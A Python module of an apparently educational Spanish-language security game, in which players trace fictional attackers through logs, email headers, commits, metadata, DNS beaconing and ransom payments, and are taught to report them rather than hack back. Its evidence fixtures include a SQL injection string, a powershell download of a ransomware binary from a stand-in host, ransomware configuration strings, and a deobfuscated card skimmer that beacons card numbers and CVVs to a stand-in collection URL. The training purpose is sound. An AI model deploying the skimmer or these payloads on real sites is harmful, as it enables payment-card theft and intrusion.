# -*- coding: utf-8 -*-
"""
CASA DE RECOMPENSAS (módulo 16): un White Hat ético rastrea al Black Hat ficticio «ESPECTRO».
Todo es FICTICIO y se resuelve analizando evidencias: logs, cabeceras, metadatos, commits y flujo de dinero.
Regla de oro del modo: se recopila evidencia, se preserva la cadena de custodia y se ENTREGA a las autoridades.
Nunca se ataca de vuelta («hack back»).
"""
import levels as _lv
import vm as _vm
from levels import LEVELS, MODULES, MODULE_ICON, LEVEL_ICON, BADGE_ICON, L, C, Q

ALIAS = "ESPECTRO"
MODULES[16] = dict(name="CASA DE RECOMPENSAS", color=160, desc="Rastrea al Black Hat «ESPECTRO» con evidencias y entrégalo a las autoridades. Herramientas reales: grep/awk/sort/sed (análisis de logs), CyberChef, whois, Burp Suite.")
MODULE_ICON[16] = "🎯"; BADGE_ICON["mod16"] = "🎯"
BADGE_ICON.update({"cazador1": "🎯", "cazador3": "🔎", "espectro": "👻"})

# ───────────── evidencias (todo ficticio) ─────────────
def _files():
    f = {}
    rows = []
    for i in range(30):
        rows.append(f'198.51.100.23 - - [17/Nov/2026:01:{10 + i // 6:02d}:{(i * 9) % 60:02d} +0000] "GET /product.php?id={i}\' OR \'1\'=\'1 HTTP/1.1" 500 311 "sqlmap/1.7"')
    for i in range(12):
        rows.append(f'10.13.37.{20 + i % 3} - - [17/Nov/2026:0{9 + i % 3}:{(i * 11) % 60:02d}:00 +0000] "GET /index.html HTTP/1.1" 200 10875 "Mozilla/5.0"')
    rows.sort(key=lambda r: r.split("[")[1])
    f["ataque.log"] = "\n".join(rows) + "\n"
    f["whois.txt"] = "\n".join([
        "inetnum:   198.51.100.0 - 198.51.100.255", "netname:   NEBULAHOST-VPS", "descr:     NebulaHost · servidores virtuales de alquiler (VPS)",
        "origin:    AS64500", "country:   ZZ", "abuse-c:   abuse@nebulahost.example",
        "remarks:   Servicio de alquiler: solo el proveedor conoce la identidad del cliente"]) + "\n"
    f["correo.txt"] = "\n".join([
        "Return-Path: <facturas@pagos-seguros.example>",
        "Received: from mail.relay-barato.example ([192.0.2.55]) by mx.tienda-demo.example; Mon, 17 Nov 2026 02:14:03 -0300",
        "Received: from [10.0.0.8] (unknown [192.0.2.55]) by mail.relay-barato.example",
        "Authentication-Results: mx.tienda-demo.example; spf=fail; dkim=none; dmarc=fail",
        'From: "Facturación Banco" <facturas@pagos-seguros.example>', "Reply-To: cobros@cuentas-rapidas.example",
        "Message-ID: <a1b2c3@relay-barato.example>", "Subject: Factura vencida · pague hoy", "X-Mailer: MassMailer 2.1",
        "Date: Mon, 17 Nov 2026 02:14:01 -0300"]) + "\n"
    f["git_log.txt"] = "\n".join([
        "Author: espectro <espectro@correo-anonimo.example> | Date: Mon Nov 10 02:15:44 2026 -0300 | add stealer module",
        "Author: espectro <espectro@correo-anonimo.example> | Date: Mon Nov 10 03:02:10 2026 -0300 | obfuscate payload",
        "Author: espectro <espectro@correo-anonimo.example> | Date: Tue Nov 11 01:48:31 2026 -0300 | add c2 panel",
        "Author: juan.mora <jmora.personal@mailbox.example> | Date: Sat Nov 08 23:41:09 2026 -0300 | fix typo (identidad git equivocada)",
        "Author: espectro <espectro@correo-anonimo.example> | Date: Wed Nov 12 02:27:55 2026 -0300 | update config"]) + "\n"
    f["documento_meta.txt"] = "\n".join([
        "File Name        : nota_rescate.pdf", "Author           : jmora-pc", "Creator          : Libre Writer 7.4",
        "Producer         : LibreOffice", "Create Date      : 2026:11:15 22:03:11-03:00", "Company          : Studio Lumen",
        "Language         : es", "Last Modified By : jmora-pc"]) + "\n"
    f["wallet_tx.csv"] = "\n".join([
        "hash,desde,hacia,monto,etiqueta", "tx1,victima-W0,espectro-W1,2.00,rescate", "tx2,espectro-W1,mezclador-W2,1.99,mixer",
        "tx3,mezclador-W2,espectro-W3,1.90,mixer", "tx4,espectro-W3,exchange-KYC-W4,1.85,exchange (KYC)"]) + "\n"
    f["expediente.txt"] = "\n".join([
        "EXPEDIENTE · ESPECTRO (ficticio)", "[ok] IP de origen y proveedor (caso 101)", "[ok] Dominio de cobro y servidor de envío (caso 102)",
        "[ok] Zona horaria e identidad filtrada (caso 103)", "[ok] Metadatos del documento (caso 104)",
        "[ok] Ruta del dinero hasta un exchange con KYC (caso 105)", "[falta] Informe formal y cadena de custodia"]) + "\n"
    return f

_vm.FILE_CONTENT.update(_files())

def _files2():
    f = {}
    f["eventos.log"] = "\n".join([
        "02:10:44 pc-contab01 outlook.exe    abre-adjunto factura_urgente.docm", "02:10:51 pc-contab01 winword.exe     macro-habilitada",
        "02:11:03 pc-contab01 powershell.exe descarga http://cdn-lento.example/k.exe", "02:11:40 pc-contab01 k.exe          inicia",
        "02:14:12 srv-archivos k.exe         acceso-remoto-smb desde pc-contab01", "02:15:30 srv-archivos k.exe         cifrado 1200-archivos",
        "02:16:02 pc-rrhh01   k.exe         acceso-remoto-smb desde srv-archivos", "02:16:44 pc-rrhh01   k.exe         cifrado 340-archivos"]) + "\n"
    f["strings_k.txt"] = "\n".join([
        "mutex=Global\\K-LOCK-7731", "c2=https://c2.cdn-lento.example/api/beacon", "wallet=kraken-W9", "nota=Sus archivos fueron cifrados. Pague 3 BTC.",
        "extension=.krk", "kill_services=backup,sql,antivirus", "delete_shadow_copies=true"]) + "\n"
    dns = []
    for i in range(8):
        for h, sec in (("pc-contab01", 0), ("srv-archivos", 20), ("pc-rrhh01", 40)):
            dns.append(f"03:{i:02d}:{sec:02d} {h} consulta c2.cdn-lento.example")
    for i, h in enumerate(["pc-ana", "pc-luis", "pc-ana", "pc-marta", "pc-luis", "pc-ana"]):
        dns.append(f"03:{i * 2 + 1:02d}:{10 + i} {h} consulta updates.sistema-legitimo.example")
    f["dns.log"] = "\n".join(sorted(dns)) + "\n"
    f["chat_negociacion.txt"] = "\n".join([
        "[KRAKEN]  Sus archivos están cifrados. Pague 3 BTC a kraken-W9 en 48 horas o publicaremos los datos.",
        "[VICTIMA] ¿Qué garantía hay de que recuperaremos todo?", "[KRAKEN]  Ninguna garantía real. Pague o pierda todo."]) + "\n"
    f["pagos_kraken.csv"] = "\n".join(["hash,desde,hacia,monto", "ty1,victima-W0,kraken-W9,3.00", "ty2,kraken-W9,espectro-W3,2.90"]) + "\n"
    vpn = []
    for h, u in (("08:55", "ana"), ("09:10", "luis"), ("09:40", "ana"), ("14:20", "luis"), ("16:05", "ana")): vpn.append(f"{h} {u} 10.20.10.{5 + len(u)} vpn-ok")
    for h in ("00:32", "01:05", "01:48", "02:15", "02:50", "03:20"): vpn.append(f"{h} mrios 203.0.113.140 vpn-ok")
    f["vpn_accesos.log"] = "\n".join(sorted(vpn)) + "\n"
    f["descargas.txt"] = "\n".join([
        "01:12 mrios clientes_2026.xlsx 850MB", "01:20 mrios facturas_2025.zip 900MB", "01:31 mrios contratos.zip 700MB",
        "01:44 mrios nominas.xlsx 800MB", "01:58 mrios clientes_historico.sql 650MB", "10:15 ana informe_mensual.docx 2MB", "11:02 luis plantilla.xlsx 1MB"]) + "\n"
    f["usb_eventos.log"] = "\n".join([
        "01:05 pc-mrios sesion-iniciada usuario=mrios", "01:30 pc-mrios USB-conectado SanDisk-32GB", "01:46 pc-mrios copia 3.9GB hacia USB",
        "01:52 pc-mrios navegador subida drive-personal.example 1.2GB", "02:05 pc-mrios USB-desconectado SanDisk-32GB"]) + "\n"
    f["correlacion.txt"] = "\n".join([
        "01:05 badge mrios entrada oficina (puerta-A)", "01:06 vpn mrios inicia sesión desde 203.0.113.140 (externa)", "01:30 usb pc-mrios SanDisk-32GB",
        "Nota: el mismo usuario figura DENTRO de la oficina y conectado por VPN desde fuera a la vez."]) + "\n"
    f["checkout.html"] = "\n".join([
        "<html><head><title>Pago · Tienda Demo</title>", '<script src="/static/app.js"></script>', '<script src="https://cdn.tienda-demo.example/jquery.min.js"></script>',
        '<script src="https://cdn-estadisticas.example/tag.js"></script>', "</head><body>", '<form id="pago" action="/pagar" method="post">',
        '<input name="card_number"><input name="cvv"><input name="nombre">', "</form></body></html>"]) + "\n"
    f["skimmer_deobf.js"] = "\n".join([
        "// skimmer desofuscado (ficticio)", "if (location.pathname.indexOf('/checkout') >= 0) {",
        "  document.getElementById('pago').addEventListener('submit', function () {", "    var d = [card_number.value, cvv.value, nombre.value];",
        "    navigator.sendBeacon('https://pagos-seguros-cdn.example/collect', d);", "  });", "}"]) + "\n"
    acc = ['203.0.113.140 - - [16/Nov/2026:22:01:10 +0000] "GET /wp-content/plugins/viejo-slider/readme.txt HTTP/1.1" 200 412',
           '203.0.113.140 - - [16/Nov/2026:22:01:42 +0000] "POST /wp-content/plugins/viejo-slider/upload.php HTTP/1.1" 200 88',
           '203.0.113.140 - - [16/Nov/2026:22:03:05 +0000] "POST /wp-content/plugins/viejo-slider/upload.php HTTP/1.1" 200 90',
           '203.0.113.140 - - [16/Nov/2026:22:05:30 +0000] "POST /wp-admin/theme-editor.php HTTP/1.1" 200 5120']
    for i in range(6): acc.append(f'10.20.30.{10 + i} - - [16/Nov/2026:09:{i * 7:02d}:00 +0000] "GET /index.php HTTP/1.1" 200 10875')
    f["acceso_admin.log"] = "\n".join(acc) + "\n"
    f["takedown.txt"] = "\n".join([
        "DOMINIOS A DAR DE BAJA", "- cdn-estadisticas.example  · registrador: RegistroUno · abuse@registrouno.example",
        "- pagos-seguros-cdn.example · hosting: NubeBarata · abuse@nubebarata.example", "ACCIONES EN EL SITIO",
        "[falta] Eliminar el script inyectado", "[falta] Rotar credenciales de administración", "[falta] Notificar a clientes afectados",
        "Estándar aplicable: PCI DSS"]) + "\n"
    return f

_vm.FILE_CONTENT.update(_files2())

def _rv(step, campo, valor):
    step["reveal"] = (campo, valor); return step

_cc, _cn, _gp = _lv._cc, _lv._cn, _lv._gp

def _case(id_, title, bounty, diff, learn, steps, files, defense=None, alias=ALIAS):
    d = L(id_, 16, title, learn, steps, files=files + ["notas.txt"], defense=defense, par=180)
    d.update(bounty=bounty, difficulty=diff, alias=alias); return d

CASES = [
    _case(101, "Caso 1 · El rastro en los logs", 500, "Fácil", [
        "ESPECTRO atacó la tienda demo anoche. Tu trabajo como White Hat: reunir EVIDENCIA, no tomar la justicia por tu mano.",
        "Los logs del servidor registran la IP, la hora y la herramienta del atacante. Una IP no es una identidad: casi siempre es un intermediario."],
      [_cn("Cuenta cuántas peticiones llegaron con la herramienta sqlmap.", "sqlmap", "ataque.log"),
       _rv(C("Agrupa esas peticiones por IP de origen (la IP está en la 1ª columna).", "awk",
             [r"grep\s+[\"']?sqlmap[\"']?\s+ataque\.log\s*\|\s*awk\s+'\{print\s+\$1\}'\s*\|\s*sort\s*(-\w+\s*)?\|\s*uniq\s+-c",
              r"cat\s+ataque\.log\s*\|\s*grep\s+[\"']?sqlmap[\"']?\s*\|\s*awk\s+'\{print\s+\$1\}'\s*\|\s*sort\s*(-\w+\s*)?\|\s*uniq\s+-c"],
             "grep sqlmap ataque.log | awk '{print $1}' | sort | uniq -c", None,
             ["Cadena: grep → awk columna 1 → sort → uniq -c.", "Escribe: grep sqlmap ataque.log | awk '{print $1}' | sort | uniq -c"]),
           "IP de origen", "198.51.100.23 (30 peticiones con sqlmap, de madrugada)"),
       C("Consulta los datos de registro (whois) de esa IP.", "whois",
         [r"whois\s+198\.51\.100\.23"], "whois 198.51.100.23",
         ["inetnum:   198.51.100.0 - 198.51.100.255", "netname:   NEBULAHOST-VPS", "descr:     NebulaHost · servidores virtuales de alquiler (VPS)",
          "origin:    AS64500", "country:   ZZ", "abuse-c:   abuse@nebulahost.example",
          "remarks:   Servicio de alquiler: solo el proveedor conoce la identidad del cliente"],
         ["Sintaxis: whois <IP>.", "Escribe exactamente: whois 198.51.100.23"],
         explain="Es la salida real del comando `whois <IP/dominio>` (o de un servicio web equivalente)."),
       _rv(Q("¿Quién conoce la identidad real del cliente de esa IP? (proveedor / ISP)", [r"proveedor|nebula|hosting|isp|vps"], "el proveedor", ["Lee el campo remarks.", "el proveedor (NebulaHost)"]),
           "Infraestructura", "VPS de alquiler de NebulaHost (AS64500)"),
       _rv(Q("¿Qué haces con esa IP: atacarla de vuelta (hack back) o reportarla?", [r"report|denunci|autoridad|abuse|no atac"], "reportarla", ["Lo ético y legal.", "reportarla al proveedor y a las autoridades"]),
           "Regla de oro", "No hack back: preservar la evidencia y reportar (abuse@ y autoridades)")],
      ["ataque.log", "whois.txt"], defense="Guarda copias hash de los logs, no ataques de vuelta y reporta al proveedor y a las autoridades."),
    _case(102, "Caso 2 · El correo de cobro", 800, "Medio", [
        "ESPECTRO también envía correos de phishing. Las cabeceras de un correo cuentan el recorrido real, aunque el remitente visible sea falso.",
        "Campos clave: Reply-To (adónde van las respuestas), Received (servidores intermedios) y Authentication-Results (SPF/DKIM/DMARC)."],
      [_cc("Lee las cabeceras completas del correo.", "correo.txt", origen="Saldría de ver las cabeceras completas de un correo real (opción «mostrar original» en Gmail/Outlook)."),
       _gp("Filtra la línea de SPF (ignora mayúsculas).", "spf", "correo.txt"),
       _rv(Q("¿Qué cabecera revela adónde irán realmente las respuestas y el cobro? (nombre)", [r"reply.?to"], "Reply-To", ["No es From.", "Reply-To"]),
           "Dominio de cobro", "cuentas-rapidas.example (Reply-To)"),
       _rv(Q("¿Qué IP aparece como origen real del envío?", [r"192\.0\.2\.55"], "192.0.2.55", ["Mira las líneas Received.", "192.0.2.55"]),
           "Servidor de envío", "192.0.2.55 · relay-barato.example"),
       _rv(Q("¿Qué zona horaria indica la cabecera Date? (UTC-?)", [r"utc.?-?3|-3|0300"], "UTC-3", ["Termina en -0300.", "UTC-3"]),
           "Zona horaria (indicio débil)", "UTC-3: puede estar falseada, solo orienta")],
      ["correo.txt"], defense="SPF, DKIM y DMARC estrictos, y formación contra phishing. Las cabeceras se pueden falsear: contrasta siempre con otras pruebas."),
    _case(103, "Caso 3 · El commit equivocado", 1000, "Medio", [
        "ESPECTRO publicó su código en un repositorio. Git guarda autor, correo y hora de cada commit: metadatos que el autor controla… hasta que se equivoca.",
        "La zona horaria constante de los commits y UNA identidad distinta pueden delatar a quien está detrás."],
      [C("Lee el historial de commits del repositorio.", "git",
         [r"git\s+log"], "git log",
         ["Author: espectro <espectro@correo-anonimo.example> | Date: Mon Nov 10 02:15:44 2026 -0300 | add stealer module",
          "Author: espectro <espectro@correo-anonimo.example> | Date: Mon Nov 10 03:02:10 2026 -0300 | obfuscate payload",
          "Author: espectro <espectro@correo-anonimo.example> | Date: Tue Nov 11 01:48:31 2026 -0300 | add c2 panel",
          "Author: juan.mora <jmora.personal@mailbox.example> | Date: Sat Nov 08 23:41:09 2026 -0300 | fix typo (identidad git equivocada)",
          "Author: espectro <espectro@correo-anonimo.example> | Date: Wed Nov 12 02:27:55 2026 -0300 | update config"],
         ["Sintaxis: git log (sobre el repositorio ya clonado).", "Escribe exactamente: git log"],
         explain="Es la salida real de `git log` sobre el repositorio, revisada en una auditoría de código/secretos."),
       _cn("Cuenta cuántos commits tienen la zona horaria -0300.", "0300", "git_log.txt"),
       Q("¿Qué zona horaria usa en todos los commits? (UTC-?)", [r"utc.?-?3|-3|0300"], "UTC-3", ["Mira el final de cada fecha.", "UTC-3"]),
       _rv(Q("¿Qué usuario de commit NO encaja con el alias «espectro»? (nombre de usuario)", [r"juan\.?mora|jmora"], "juan.mora", ["Un autor con otro correo.", "juan.mora"]),
           "Identidad filtrada", "commit con autor «juan.mora» <jmora.personal@mailbox.example>"),
       _rv(Q("¿Qué error cometió? (una idea)", [r"identidad|personal|correo|mezcl|olvid|equivoc"], "mezcló su identidad personal con la anónima", ["Usó la cuenta equivocada.", "mezcló su identidad personal con la de «espectro»"]),
           "Error de OPSEC", "Mezcló su identidad personal con la anónima en git")],
      ["git_log.txt"], defense="Un correo personal en un commit anónimo es un error clásico de OPSEC. Para ti: configura identidades distintas por proyecto."),
    _case(104, "Caso 4 · Metadatos del documento", 1200, "Medio", [
        "La nota de rescate era un PDF. Los documentos guardan metadatos: autor, programa, empresa y fecha de creación.",
        "Un documento sin limpiar suele ser más delator que cualquier IP."],
      [C("Lee los metadatos del documento con exiftool.", "exiftool",
         [r"exiftool\s+(-a\s+)?nota_rescate\.pdf"], "exiftool nota_rescate.pdf",
         ["File Name        : nota_rescate.pdf", "Author           : jmora-pc", "Creator          : Libre Writer 7.4",
          "Producer         : LibreOffice", "Create Date      : 2026:11:15 22:03:11-03:00", "Company          : Studio Lumen",
          "Language         : es", "Last Modified By : jmora-pc"],
         ["Sintaxis: exiftool <archivo>.", "Escribe exactamente: exiftool nota_rescate.pdf"],
         explain="Es la salida real de exiftool sobre un documento/foto; aquí se aplicó directo al PDF de la nota de rescate."),
       C("Filtra las líneas que mencionan al autor (ignora mayúsculas).", "grep", _lv._grep("author", "documento_meta.txt"), "grep -i author documento_meta.txt", None,
         ["grep -i ignora mayúsculas.", "Escribe: grep -i author documento_meta.txt"]),
       _rv(Q("¿Qué nombre de equipo o usuario quedó en los metadatos?", [r"jmora"], "jmora-pc", ["Mira Author.", "jmora-pc"]),
           "Equipo del sospechoso", "jmora-pc · Company: Studio Lumen"),
       Q("¿Qué dato enlaza este documento con el commit del caso anterior?", [r"jmora|juan|usuario|nombre"], "jmora", ["Aparece en ambos sitios.", "el usuario jmora / juan.mora"]),
       Q("¿Qué debería haber hecho antes de publicar el documento?", [r"limpi|borrar|elimin|metadat|sanit"], "limpiar los metadatos", ["Quitar lo que delata.", "limpiar los metadatos"])],
      ["documento_meta.txt"], defense="Limpia los metadatos antes de compartir documentos (en tu organización, también)."),
    _case(105, "Caso 5 · Siguiendo el dinero", 1500, "Alto", [
        "El rescate se pidió en criptomoneda. Una blockchain pública registra TODAS las transacciones: se puede seguir el dinero aunque no se conozca al titular.",
        "El dinero suele pasar por mezcladores, pero al cobrar casi siempre llega a un exchange que exige identificación (KYC)."],
      [_cc("Lee las transacciones del rescate.", "wallet_tx.csv", origen="Saldría de un explorador de blockchain público (Etherscan, Blockchain.com) al rastrear la wallet del rescate."),
       _cn("Cuenta cuántas transacciones llegan a un exchange.", "exchange", "wallet_tx.csv"),
       _rv(Q("¿A qué cuenta pueden pedir los datos reales las autoridades? (nombre)", [r"exchange|w4|kyc"], "exchange-KYC-W4", ["Es la que identifica a sus clientes.", "exchange-KYC-W4"]),
           "Cobro del rescate", "mezclador → exchange con KYC (W4): titular identificable"),
       Q("¿Qué tiene de especial una blockchain pública para una investigación?", [r"public|visible|trazab|rastre|registr"], "todo es público y trazable", ["Todo queda escrito.", "las transacciones son públicas y trazables"]),
       Q("¿Cómo obtienen las autoridades la identidad del titular de esa cuenta?", [r"orden|judicial|legal|requer|solicit"], "con una orden judicial", ["Con un trámite formal.", "con una solicitud u orden judicial al exchange"])],
      ["wallet_tx.csv"], defense="Reporta la dirección de cobro a las autoridades y al exchange; ellos pueden congelar fondos con orden legal."),
    _case(106, "Caso 6 · El expediente final", 2000, "Alto", [
        "Ya tienes IP, proveedor, dominio de cobro, zona horaria, identidad filtrada, metadatos y la ruta del dinero. Falta lo más importante: entregarlo bien.",
        "Una prueba solo vale si es íntegra: hashes, fechas y cadena de custodia. Y el cazarrecompensas ético entrega, no ejecuta."],
      [_cc("Lee el estado del expediente.", "expediente.txt", origen="Es el expediente que redacta el propio investigador conforme avanza el caso."),
       _cn("Cuenta cuántos puntos del expediente están en [ok].", "[ok]", "expediente.txt"),
       Q("¿Qué garantiza que tus pruebas valgan ante un juez?", [r"cadena de custodia|custodia|hash|integridad"], "la cadena de custodia", ["Registro de quién tuvo qué y cuándo.", "la cadena de custodia"]),
       Q("¿A quién entregas el expediente?", [r"autoridad|polic|fiscal|cert|ministerio|ciber"], "a las autoridades", ["No a un foro ni a un periodista.", "a las autoridades (policía cibernética / CERT)"]),
       _rv(Q("¿Puede un cazarrecompensas ético cobrar por «hackear de vuelta»? (si/no)", [r"^no\b"], "no", ["Sería un delito.", "no"]),
           "Resultado", "ESPECTRO identificado: expediente entregado a las autoridades. Caso cerrado.")],
      ["expediente.txt"], defense="Entrega el expediente completo con hashes y cadena de custodia. La justicia la imparten las autoridades."),
]

import re as _re
def _ucnt(goal, pat, col, f):
    e, ff = _re.escape(pat), _re.escape(f)
    acc = [rf"grep\s+[\"']?{e}[\"']?\s+{ff}\s*\|\s*awk\s+'\{{print\s+\${col}\}}'\s*\|\s*sort\s*(-\w+\s*)?\|\s*uniq\s+-c",
           rf"cat\s+{ff}\s*\|\s*grep\s+[\"']?{e}[\"']?\s*\|\s*awk\s+'\{{print\s+\${col}\}}'\s*\|\s*sort\s*(-\w+\s*)?\|\s*uniq\s+-c"]
    sol = f"grep {pat} {f} | awk '{{print ${col}}}' | sort | uniq -c"
    return C(goal, "awk", acc, sol, None, [f"Cadena: grep → awk columna {col} → sort → uniq -c.", f"Escribe: {sol}"])

def _gi(goal, p, f):
    return C(goal, "grep", _lv._grep(p, f), f"grep -i {p} {f}", None, ["grep -i ignora mayúsculas.", f"Escribe: grep -i {p} {f}"])

K, T, A = "KRAKEN", "TOPO", "ARANEA"
CASES += [
    # ── KRAKEN · ransomware ──
    _case(107, "Kraken 1 · Paciente cero", 1000, "Medio", [
        "KRAKEN cifra servidores y exige rescate. Antes de reparar, hay que saber DÓNDE empezó: el «paciente cero».",
        "Una línea de tiempo de eventos ordenada por hora suele mostrar la primera acción sospechosa."],
      [_cc("Lee la línea de tiempo de eventos del incidente.", "eventos.log", origen="Es la línea de tiempo que reconstruye el equipo de respuesta a incidentes a partir de logs de varias fuentes (SIEM/EDR)."),
       _gp("Busca cuándo se abrió el adjunto sospechoso.", "abre-adjunto", "eventos.log"),
       _rv(Q("¿Qué equipo fue el paciente cero? (nombre)", [r"contab"], "pc-contab01", ["El que abrió el adjunto.", "pc-contab01"]), "Paciente cero", "pc-contab01 (equipo de contabilidad)"),
       _rv(Q("¿Cuál fue el vector de entrada? (una idea)", [r"adjunt|macro|phishing|correo|docm"], "un adjunto con macro", ["Mira el primer evento.", "un adjunto con macro (phishing)"]), "Vector de entrada", "adjunto con macro: factura_urgente.docm"),
       Q("¿Cómo se propagó a los servidores? (protocolo)", [r"smb|compartid|red"], "SMB", ["Busca «acceso-remoto».", "SMB (recursos compartidos)"])],
      ["eventos.log"], defense="Macros deshabilitadas por defecto, filtrado de adjuntos, segmentación y respaldos offline.", alias=K),
    _case(108, "Kraken 2 · Indicadores en el binario", 1200, "Medio", [
        "Analizar las cadenas de texto de un malware (en laboratorio) revela dominios, mutex y notas de rescate: los IOC (indicadores de compromiso).",
        "Los IOC sirven para buscar la misma amenaza en otros equipos y bloquearla."],
      [C("Extrae las cadenas de texto legibles del binario del malware.", "strings",
         [r"strings\s+(-n\s*\d+\s+)?malware\.bin"], "strings malware.bin",
         ["mutex=Global\\K-LOCK-7731", "c2=https://c2.cdn-lento.example/api/beacon", "wallet=kraken-W9", "nota=Sus archivos fueron cifrados. Pague 3 BTC.",
          "extension=.krk", "kill_services=backup,sql,antivirus", "delete_shadow_copies=true"],
         ["Sintaxis: strings <binario>.", "Escribe exactamente: strings malware.bin"],
         explain="Saldría de ejecutar `strings` sobre el binario del malware durante un análisis estático."),
       _gi("Filtra las líneas con direcciones (c2).", "c2", "strings_k.txt"),
       _rv(Q("¿Qué dominio usa como servidor de control (C2)?", [r"c2\.cdn-lento\.example|cdn-lento"], "c2.cdn-lento.example", ["Está en la URL.", "c2.cdn-lento.example"]), "Servidor C2", "c2.cdn-lento.example"),
       Q("¿Qué extensión añade a los archivos cifrados?", [r"krk"], ".krk", ["Mira «extension».", ".krk"]),
       Q("¿Qué permite buscar esta misma amenaza en otros equipos?", [r"ioc|indicador|firma|yara|hash"], "IOC", ["Son «indicadores de…».", "los IOC (indicadores de compromiso)"])],
      ["strings_k.txt"], defense="Comparte los IOC con tu SOC, bloquéalos en el firewall y busca el mutex y los dominios en todos los equipos.", alias=K),
    _case(109, "Kraken 3 · Latidos hacia el C2", 1400, "Alto", [
        "Un equipo infectado «llama a casa» con regularidad (beaconing). El patrón periódico en los DNS delata la infección aunque el tráfico vaya cifrado.",
        "Contar cuántos equipos consultan el mismo dominio dudoso mide el alcance del incidente."],
      [_cn("Cuenta cuántas consultas DNS van al dominio c2.cdn-lento.example.", "cdn-lento", "dns.log"),
       _ucnt("Agrupa esas consultas por equipo (el equipo está en la 2ª columna).", "cdn-lento", 2, "dns.log"),
       _rv(Q("¿Cuántos equipos están contactando al C2? (número)", [r"^3$|tres"], "3", ["Cuenta las líneas del resultado.", "3"]), "Alcance", "3 equipos infectados: pc-contab01, srv-archivos, pc-rrhh01"),
       _rv(Q("¿Cada cuántos segundos late cada equipo? (número)", [r"60"], "60", ["Mira las horas de un mismo equipo.", "60"]), "Infraestructura C2", "latido cada 60 s hacia c2.cdn-lento.example"),
       Q("¿Cómo se llama ese patrón de conexión periódica?", [r"beacon|latido"], "beaconing", ["Como una «baliza».", "beaconing"])],
      ["dns.log"], defense="Bloquea el dominio en el DNS, aísla los equipos y revisa DNS con detección de patrones periódicos.", alias=K),
    _case(110, "Kraken 4 · Rescate, respaldo y dinero", 1800, "Alto", [
        "Pagar el rescate no garantiza recuperar nada y financia al grupo. La mejor respuesta es tener respaldos probados y desconectados.",
        "Pero el dinero deja rastro: si una wallet se reutiliza, conecta a dos operaciones aparentemente distintas."],
      [_cc("Lee la negociación del rescate.", "chat_negociacion.txt", origen="Es la transcripción de un chat de negociación de ransomware, recuperada por el equipo de respuesta a incidentes desde el portal de los atacantes."),
       _gp("Busca a dónde fue el dinero después de pagar (espectro).", "espectro", "pagos_kraken.csv"),
       _rv(Q("¿Qué wallet reutilizada conecta a KRAKEN con ESPECTRO?", [r"espectro.?w3|w3"], "espectro-W3", ["La del cobro final.", "espectro-W3"]), "Conexión con ESPECTRO", "reutiliza la wallet espectro-W3: mismo ecosistema criminal"),
       Q("¿Es recomendable pagar el rescate? (si/no)", [r"^no\b|no pag|no es"], "no", ["No hay garantías.", "no"]),
       _rv(Q("¿Qué te permite restaurar sin pagar?", [r"respald|backup|copia"], "respaldos offline", ["Copias fuera de la red.", "respaldos offline y probados"]), "Resultado", "KRAKEN vinculado a ESPECTRO · expediente a las autoridades")],
      ["chat_negociacion.txt", "pagos_kraken.csv"], defense="Respaldos 3-2-1 offline, plan de respuesta y reporte a las autoridades; no pagar sin asesoría legal.", alias=K),
    # ── TOPO · amenaza interna ──
    _case(111, "Topo 1 · Accesos de madrugada", 900, "Medio", [
        "Una amenaza interna es alguien con acceso legítimo que lo usa mal. Los logs de VPN muestran quién entra a horas raras.",
        "Contar sesiones por usuario es el primer filtro; después se contrasta con su rol y su horario."],
      [_cc("Lee los accesos VPN del día.", "vpn_accesos.log", origen="Es el log real del servidor VPN (OpenVPN/WireGuard) con los accesos del día."),
       C("Cuenta las sesiones por usuario (el usuario está en la 2ª columna).", "awk", [r"awk\s+'\{print\s+\$2\}'\s+vpn_accesos\.log\s*\|\s*sort\s*(-\w+\s*)?\|\s*uniq\s+-c", r"cat\s+vpn_accesos\.log\s*\|\s*awk\s+'\{print\s+\$2\}'\s*\|\s*sort\s*(-\w+\s*)?\|\s*uniq\s+-c"],
         "awk '{print $2}' vpn_accesos.log | sort | uniq -c", None, ["Cadena: awk columna 2 → sort → uniq -c.", "Escribe: awk '{print $2}' vpn_accesos.log | sort | uniq -c"]),
       _rv(Q("¿Qué usuario tiene más sesiones, todas de madrugada?", [r"mrios"], "mrios", ["Tiene 6.", "mrios"]), "Cuenta sospechosa", "mrios: 6 sesiones VPN de madrugada desde 203.0.113.140"),
       Q("¿Qué control detecta accesos fuera de horario?", [r"siem|alerta|ueba|monitor|log"], "alertas SIEM", ["Algo que vigila y avisa.", "alertas en un SIEM"])],
      ["vpn_accesos.log"], defense="Alertas por horario y ubicación inusual, MFA y revisión periódica de accesos.", alias=T),
    _case(112, "Topo 2 · El volumen delata", 1100, "Medio", [
        "La exfiltración se nota en el volumen: muchas descargas grandes, de madrugada, de datos que el usuario no usa en su trabajo.",
        "Un sistema DLP (prevención de pérdida de datos) alerta o bloquea esas salidas."],
      [_cc("Lee el registro de descargas.", "descargas.txt", origen="Es el historial real de descargas del navegador o el log del proxy/firewall de la organización."),
       _cn("Cuenta cuántas descargas hizo mrios.", "mrios", "descargas.txt"),
       _rv(Q("¿Qué tipo de información se llevó principalmente? (una idea)", [r"cliente|nomina|factura|contrato|dato"], "datos de clientes", ["Mira los nombres de archivo.", "base de clientes y documentos"]), "Dato exfiltrado", "clientes, facturas, contratos y nóminas (~3.9 GB en 5 descargas)"),
       Q("¿Qué sistema alerta o bloquea fugas de datos? (siglas)", [r"dlp|prevencion de perdida|fuga"], "DLP", ["Data Loss Prevention.", "DLP"])],
      ["descargas.txt"], defense="DLP, límites de descarga, mínimo privilegio y alertas por volumen inusual.", alias=T),
    _case(113, "Topo 3 · USB y nube personal", 1300, "Alto", [
        "Los datos salen por pocos canales: USB, correo y almacenamiento en la nube personal. Los eventos del equipo lo registran.",
        "Cerrar canales (bloquear USB, filtrar nubes personales) es más barato que investigar después."],
      [_cc("Lee los eventos del equipo de mrios.", "usb_eventos.log", origen="Saldría del log de auditoría USB del sistema (usbmon en Linux o el Visor de Eventos en Windows)."),
       _gi("Filtra los eventos de USB (ignora mayúsculas).", "usb", "usb_eventos.log"),
       _rv(Q("¿Qué dispositivo USB conectó?", [r"sandisk"], "SanDisk-32GB", ["Mira el evento USB-conectado.", "SanDisk-32GB"]), "Canal de fuga", "USB SanDisk-32GB + subida a drive-personal.example"),
       Q("¿A qué tipo de servicio subió también datos? (una idea)", [r"nube|drive|personal"], "nube personal", ["Aparece en la 4ª línea.", "una nube personal (drive-personal.example)"]),
